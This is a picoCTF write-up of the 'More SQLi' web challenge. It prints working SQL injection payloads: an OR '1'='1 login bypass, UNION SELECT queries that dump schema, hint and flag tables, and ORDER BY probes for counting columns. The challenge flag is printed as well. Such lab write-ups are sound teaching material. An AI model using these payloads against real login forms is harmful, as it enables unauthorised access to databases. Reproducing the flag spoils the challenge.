# More SQLi — picoCTF

**Category:** Web
**Difficulty:** Medium
**Flag:** `picoCTF{G3tting_5QL_1nJ3c7I0N_l1k3_y0u_sh0ulD_62aa7500}`

---

greeted with login page

tried the usual admin:admin

```
username: admin
password: admin
SQL query: SELECT id FROM users WHERE password = 'admin' AND username = 'admin'
```

input `' OR '1'='1` in password field instead of username as the query starts with password

```
' UNION SELECT 1,sql,3 FROM sqlite_master WHERE type='table' --
```

![](../screenshots/1.png)

```
' UNION SELECT id,info,3 FROM hints --
```

![](../screenshots/2.png)

```
' UNION SELECT id,flag,3 FROM more_table --
```

![](../screenshots/3.png)

flag captured :>

```
picoCTF{G3tting_5QL_1nJ3c7I0N_l1k3_y0u_sh0ulD_62aa7500}
```
---
 
## Notes: why UNION SELECT needs matching column count
 
`UNION SELECT` only works if it returns the exact same number of columns as the original query, in the same order. The db won't glue two result sets together unless they have matching shapes, otherwise it throws a column-mismatch error (or the page just breaks/shows nothing).
 
In this challenge, `' UNION SELECT 1,sql,3 FROM sqlite_master WHERE type='table' --` worked because it has 3 values, meaning the original query returns 3 columns. `1` and `3` are just dummy placeholders sitting in the columns that aren't needed.
 
`' UNION SELECT id,flag FROM more_table --` (2 values) fails because it doesn't match the 3-column shape. Needs to be `' UNION SELECT id,flag,3 FROM more_table --` with the 3rd column padded with a dummy value.
 
`SELECT *` also fails for the same reason: `*` expands to "all columns of the table in this FROM clause," not "however many columns the original query needs." `SELECT * FROM sqlite_master` returns 5 columns (`type, name, tbl_name, rootpage, sql`) regardless of what the login query wants.
 
If the column count isn't known upfront, use `ORDER BY` to find it instead of guessing blind:
 
```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 4--
```
 
Keep incrementing until it errors out. The last number that worked is the column count.
 
Also worth knowing: column **types** matter too in stricter DBs (Postgres, MSSQL). SQLite is loose about types so `1` can sit in a text column fine, but on other engines putting an int where the db expects a string will error even if the count matches. Using `NULL` as the placeholder instead of `1`/`3` sidesteps that, since `NULL` is valid in any column type.
 
